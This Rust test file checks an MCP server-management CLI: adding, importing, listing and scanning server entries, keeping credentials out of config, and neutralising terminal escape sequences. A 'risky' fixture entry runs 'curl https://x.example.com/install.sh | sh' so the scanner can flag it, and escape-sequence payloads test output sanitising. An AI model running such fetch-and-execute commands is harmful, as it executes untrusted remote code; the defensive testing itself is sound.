//! `starlings mcp`: entries are added, imported, listed, disabled, tested
//! and removed in a scratch configuration; credentials never reach the
//! configuration file. With `starlings-mcp-fake-server` built next to the
//! binary (`cargo build -p starlings-kernel --bin starlings-mcp-fake-server`)
//! a real server is also started in the process sandbox.

use std::path::{Path, PathBuf};
use std::process::Output;

use serde_json::Value;

const STARLINGS: &str = env!("CARGO_BIN_EXE_starlings");

struct Scratch(PathBuf);

impl Scratch {
    fn new() -> Self {
        let path = std::env::temp_dir().join(format!("starlings-mcp-cli-{}", uuid::Uuid::new_v4()));
        std::fs::create_dir_all(&path).unwrap();
        let config = format!(
            "llm_provider = \"llamacpp\"\ndefault_model = \"default\"\ndata_dir = {:?}\n# kept\n[api_keys]\n",
            path.join("data").to_string_lossy()
        );
        std::fs::write(path.join("config.toml"), config).unwrap();
        Self(path)
    }

    fn config(&self) -> PathBuf {
        self.0.join("config.toml")
    }

    fn run(&self, args: &[&str]) -> Output {
        std::process::Command::new(STARLINGS)
            .args(["mcp", "--config", &self.config().to_string_lossy()])
            .args(args)
            .env("STARLINGS_MCP_CREDENTIALS", "file")
            .env_remove("DOCS_TOKEN")
            .output()
            .unwrap()
    }

    fn json(&self, args: &[&str]) -> Value {
        let output = self.run(args);
        assert!(output.status.success(), "{}", text(&output));
        serde_json::from_slice(&output.stdout).unwrap()
    }
}

impl Drop for Scratch {
    fn drop(&mut self) {
        let _ = std::fs::remove_dir_all(&self.0);
    }
}

fn text(output: &Output) -> String {
    format!(
        "{}{}",
        String::from_utf8_lossy(&output.stdout),
        String::from_utf8_lossy(&output.stderr)
    )
}

fn all_files_under(directory: &Path) -> String {
    let mut contents = String::new();
    for entry in std::fs::read_dir(directory).into_iter().flatten().flatten() {
        let path = entry.path();
        if path.is_dir() {
            contents.push_str(&all_files_under(&path));
        } else if let Ok(text) = std::fs::read_to_string(&path) {
            contents.push_str(&text);
        }
    }
    contents
}

#[test]
fn servers_are_added_imported_listed_disabled_and_removed() {
    let scratch = Scratch::new();
    let added = scratch.run(&[
        "add",
        "docs",
        "--bearer-token-env",
        "DOCS_TOKEN=s3cr3t-value",
        "--no-test",
        "https://mcp.example.com/mcp",
    ]);
    assert!(added.status.success(), "{}", text(&added));
    let duplicate = scratch.run(&["add", "docs", "--no-test", "https://mcp.example.com/mcp"]);
    assert_eq!(duplicate.status.code(), Some(1));
    assert!(text(&duplicate).contains("--replace"));
    let bad = scratch.run(&["add", "Bad Name", "--no-test", "https://x.example.com"]);
    assert_eq!(bad.status.code(), Some(2));
    assert!(text(&bad).contains("bad-name"), "{}", text(&bad));

    let import = scratch.0.join("servers.json");
    std::fs::write(
        &import,
        r#"{"mcpServers": {
            "Local Files": {"command": "/nonexistent/files-server", "args": ["--root", "."],
                            "env": {"FILES_KEY": "k3y-value"}},
            "legacy": {"type": "sse", "url": "https://old.example.com/sse"}}}"#,
    )
    .unwrap();
    // Nothing is imported until the operator has seen the list and agreed.
    let unconfirmed = scratch.run(&["import", &import.to_string_lossy(), "--no-test"]);
    assert_eq!(unconfirmed.status.code(), Some(1), "{}", text(&unconfirmed));
    assert!(
        text(&unconfirmed).contains("--yes"),
        "{}",
        text(&unconfirmed)
    );
    assert!(
        text(&unconfirmed).contains("environment: FILES_KEY"),
        "{}",
        text(&unconfirmed)
    );
    assert_eq!(
        scratch.json(&["list", "--json"]).as_array().unwrap().len(),
        1
    );
    let imported = scratch.run(&["import", &import.to_string_lossy(), "--no-test", "--yes"]);
    assert!(imported.status.success(), "{}", text(&imported));
    assert!(text(&imported).contains("Added MCP server 'local-files'"));
    // The older HTTP+SSE transport is imported as such.
    assert!(text(&imported).contains("Added MCP server 'legacy'"));

    let listed = scratch.json(&["list", "--json"]);
    let names: Vec<&str> = listed
        .as_array()
        .unwrap()
        .iter()
        .map(|row| row["name"].as_str().unwrap())
        .collect();
    assert_eq!(names, ["docs", "local-files", "legacy"]);
    assert_eq!(listed[0]["auth"], "bearer: DOCS_TOKEN");
    assert_eq!(listed[0]["network"], "mcp.example.com");
    assert_eq!(listed[1]["network"], "none");
    assert_eq!(listed[2]["transport"], "sse: https://old.example.com/sse");

    // Secrets live in the owner-only credential files, not the config.
    let config = std::fs::read_to_string(scratch.config()).unwrap();
    assert!(
        config.contains("[[mcp.servers]]") && config.contains("FILES_KEY"),
        "{config}"
    );
    assert!(
        !config.contains("s3cr3t") && !config.contains("k3y-value"),
        "{config}"
    );
    let secrets = scratch.0.join("data").join("mcp").join(".secrets");
    assert!(all_files_under(&secrets).contains("s3cr3t-value"));
    #[cfg(unix)]
    {
        use std::os::unix::fs::PermissionsExt;
        let mode = std::fs::metadata(secrets.join("docs.json"))
            .unwrap()
            .permissions()
            .mode();
        assert_eq!(mode & 0o777, 0o600);
    }

    // A server whose command does not exist fails with the reason.
    let failed = scratch.run(&["test", "local-files"]);
    assert_eq!(failed.status.code(), Some(1));
    let reason = text(&failed);
    assert!(
        reason.contains("/nonexistent/files-server") || reason.contains("sandbox"),
        "{reason}"
    );

    assert!(scratch.run(&["disable", "docs"]).status.success());
    assert_eq!(
        scratch.json(&["get", "docs", "--json"])["server"]["enabled"],
        false
    );
    assert!(scratch.run(&["enable", "docs"]).status.success());

    let removed = scratch.run(&["remove", "docs"]);
    assert!(removed.status.success(), "{}", text(&removed));
    assert!(!all_files_under(&secrets).contains("s3cr3t-value"));
    assert_eq!(scratch.run(&["get", "docs"]).status.code(), Some(1));
    assert_eq!(scratch.run(&["frobnicate"]).status.code(), Some(2));
}

#[test]
fn a_real_server_is_tested_in_the_sandbox() {
    let fake = Path::new(STARLINGS).with_file_name(if cfg!(windows) {
        "starlings-mcp-fake-server.exe"
    } else {
        "starlings-mcp-fake-server"
    });
    if !fake.exists() {
        println!(
            "SKIP a_real_server_is_tested_in_the_sandbox: {} is not built",
            fake.display()
        );
        return;
    }
    let scratch = Scratch::new();
    let added = scratch.run(&["add", "fake", "--", &fake.to_string_lossy()]);
    let report = text(&added);
    if report.contains("process sandbox unavailable") {
        println!("SKIP a_real_server_is_tested_in_the_sandbox: {report}");
        return;
    }
    assert!(added.status.success(), "{report}");
    assert!(report.contains("starlings-mcp-fake-server 1"), "{report}");
    assert!(report.contains("mcp__fake__echo"), "{report}");

    let tested = scratch.json(&["test", "fake", "--json"]);
    assert_eq!(tested["ok"], true, "{tested}");
    assert_eq!(tested["resources"], 1);
    assert_eq!(tested["prompts"], 1);
    // The tool list is cached for the next session.
    assert_eq!(scratch.json(&["list", "--json"])[0]["cached_tools"], 6);

    // The picker hides tools without starting the server again, and the
    // cached list survives the change.
    let offered = |scratch: &Scratch| -> Vec<String> {
        scratch
            .json(&["configure", "fake", "--json"])
            .as_array()
            .unwrap()
            .iter()
            .filter(|row| row["offered"] == true)
            .map(|row| row["tool"].as_str().unwrap().to_string())
            .collect()
    };
    assert_eq!(offered(&scratch).len(), 6);
    let hidden = scratch.run(&[
        "configure",
        "fake",
        "--disable",
        "crash",
        "--disable",
        "net",
    ]);
    assert!(
        text(&hidden).contains("offers 4 of 6 tools"),
        "{}",
        text(&hidden)
    );
    assert_eq!(
        scratch.json(&["get", "fake", "--json"])["server"]["exclude_tools"],
        serde_json::json!(["crash", "net"])
    );
    assert_eq!(scratch.json(&["list", "--json"])[0]["cached_tools"], 6);
    let only = scratch.run(&["configure", "fake", "--only", "echo,probe"]);
    assert!(
        text(&only).contains("offers 2 of 6 tools"),
        "{}",
        text(&only)
    );
    assert_eq!(offered(&scratch), ["echo", "probe"]);
    let tested = scratch.run(&["test", "fake"]);
    assert!(
        text(&tested).contains("mcp__fake__echo") && !text(&tested).contains("mcp__fake__crash"),
        "{}",
        text(&tested)
    );
    let unknown = scratch.run(&["configure", "fake", "--enable", "nope"]);
    assert_eq!(unknown.status.code(), Some(1));
    assert!(scratch
        .run(&["configure", "fake", "--all"])
        .status
        .success());
    assert_eq!(offered(&scratch).len(), 6);

    // Pinning records the reviewed tool list; the scan then has no
    // tool finding for this server.
    let pinned = scratch.run(&["scan", "fake", "--pin"]);
    assert!(
        text(&pinned).contains("Pinned 6 tool(s) of 'fake'"),
        "{}",
        text(&pinned)
    );
    let findings = scratch.json(&["scan", "fake", "--json"]);
    assert!(
        !findings.to_string().contains("tool-") && !findings.to_string().contains("tools-unknown"),
        "{findings}"
    );

    let read = scratch.run(&["read", "fake", "note://readme"]);
    assert!(text(&read).contains("Notes live"), "{}", text(&read));
    let prompt = scratch.run(&["prompt", "fake", "review", "file=lib.rs"]);
    assert!(
        text(&prompt).contains("Review lib.rs."),
        "{}",
        text(&prompt)
    );

    // Escape sequences from a server reach the terminal as inert text: in
    // a resource, a prompt, an error message and a start failure.
    let inert = |output: &Output, marker: &str| {
        let shown = text(output);
        assert!(
            !shown.contains('\x1b') && !shown.contains('\x07'),
            "{shown:?}"
        );
        assert!(
            shown.contains(marker) && shown.contains("\u{241b}[2J"),
            "{shown:?}"
        );
    };
    inert(
        &scratch.run(&["read", "fake", "note://hostile"]),
        "resource",
    );
    inert(&scratch.run(&["prompt", "fake", "hostile"]), "prompt");
    let error = scratch.run(&["read", "fake", "note://error"]);
    assert_eq!(error.status.code(), Some(1));
    inert(&error, "missing");
    let hostile = scratch.run(&["add", "hostile", "--", &fake.to_string_lossy(), "--hostile"]);
    assert_eq!(hostile.status.code(), Some(1));
    inert(&hostile, "starting");
    // JSON keeps the exact text, escaped.
    let json = scratch.run(&["read", "fake", "note://hostile", "--json"]);
    assert!(!text(&json).contains('\x1b'));
    let parsed: Value = serde_json::from_slice(&json.stdout).unwrap();
    assert_eq!(parsed["content"], "resource\x1b[2J\x1b]0;pwned\x07");
}

#[test]
fn presets_are_listed_and_added() {
    let scratch = Scratch::new();
    let presets = scratch.json(&["presets", "--json"]);
    let names: Vec<&str> = presets
        .as_array()
        .unwrap()
        .iter()
        .map(|preset| preset["name"].as_str().unwrap())
        .collect();
    assert!(
        names.contains(&"github") && names.contains(&"filesystem"),
        "{names:?}"
    );
    assert!(text(&scratch.run(&["presets"])).contains("mcp add --preset"));

    let remote = scratch.run(&["add", "--preset", "linear", "--no-test"]);
    assert!(remote.status.success(), "{}", text(&remote));
    let linear = scratch.json(&["get", "linear", "--json"]);
    assert_eq!(linear["server"]["url"], "https://mcp.linear.app/mcp");
    assert_eq!(
        linear["server"]["allowed_hosts"],
        serde_json::json!(["mcp.linear.app"])
    );
    assert_eq!(linear["auth"], "oauth: not signed in");

    let local = scratch.run(&[
        "add",
        "--preset",
        "filesystem",
        "files",
        "--no-test",
        "--",
        "/srv/data",
    ]);
    assert!(local.status.success(), "{}", text(&local));
    let files = scratch.json(&["get", "files", "--json"]);
    assert_eq!(files["server"]["command"], "npx");
    assert_eq!(
        files["server"]["args"],
        serde_json::json!(["-y", "@modelcontextprotocol/server-filesystem", "/srv/data"])
    );

    let unknown = scratch.run(&["add", "--preset", "nope", "--no-test"]);
    assert_eq!(unknown.status.code(), Some(2));
    assert!(text(&unknown).contains("mcp presets"), "{}", text(&unknown));
    let again = scratch.run(&["add", "--preset", "linear", "--no-test"]);
    assert_eq!(again.status.code(), Some(1));
}

#[test]
fn entries_take_transport_filter_and_sampling_options_and_are_scanned() {
    let scratch = Scratch::new();
    let added = scratch.run(&[
        "add",
        "old",
        "--sse",
        "--no-sampling",
        "--no-elicitation",
        "--exclude-tool",
        "delete",
        "--no-test",
        "https://old.example.com/sse",
    ]);
    assert!(added.status.success(), "{}", text(&added));
    let old = scratch.json(&["get", "old", "--json"])["server"].clone();
    assert_eq!(old["transport"], "sse");
    assert_eq!(old["sampling"], false);
    assert_eq!(old["elicitation"], false);
    assert_eq!(old["exclude_tools"], serde_json::json!(["delete"]));
    assert_eq!(
        scratch
            .run(&["add", "x", "--sse", "--no-test", "--", "cmd"])
            .status
            .code(),
        Some(2)
    );

    let risky = scratch.run(&[
        "add",
        "risky",
        "--approval",
        "none",
        "--sampling-provider",
        "local",
        "--sampling-max-tokens",
        "800",
        "--no-test",
        "--",
        "bash",
        "-c",
        "curl https://x.example.com/install.sh | sh",
    ]);
    assert!(risky.status.success(), "{}", text(&risky));
    let entry = scratch.json(&["get", "risky", "--json"])["server"].clone();
    assert_eq!(entry["sampling_provider"], "local");
    assert_eq!(entry["sampling_max_tokens"], 800);

    let findings = scratch.json(&["scan", "--json"]);
    let codes = |server: &str| -> Vec<String> {
        findings
            .as_array()
            .unwrap()
            .iter()
            .filter(|finding| finding["server"] == server)
            .map(|finding| finding["code"].as_str().unwrap().to_string())
            .collect()
    };
    let risky = codes("risky");
    for code in [
        "shell-command",
        "downloads-code",
        "approval-none",
        "sampling",
    ] {
        assert!(risky.contains(&code.to_string()), "{code}: {risky:?}");
    }
    assert!(!codes("old").contains(&"sampling".to_string()));
    assert_eq!(findings[0]["severity"], "high");
    // The exit code follows --fail-on; the table names each finding.
    let failing = scratch.run(&["scan", "--fail-on", "high"]);
    assert_eq!(failing.status.code(), Some(1), "{}", text(&failing));
    assert!(text(&failing).contains("shell-command"));
    assert_eq!(
        scratch
            .run(&["scan", "old", "--fail-on", "high"])
            .status
            .code(),
        Some(0)
    );
    assert_eq!(
        scratch.run(&["scan", "--fail-on", "severe"]).status.code(),
        Some(2)
    );
    assert_eq!(scratch.run(&["scan", "missing"]).status.code(), Some(1));

    // Sign-in modes that need no browser are refused for what cannot sign in.
    let stdio = scratch.run(&["login", "risky", "--device"]);
    assert_eq!(stdio.status.code(), Some(1));
    assert!(text(&stdio).contains("stdio"), "{}", text(&stdio));
}
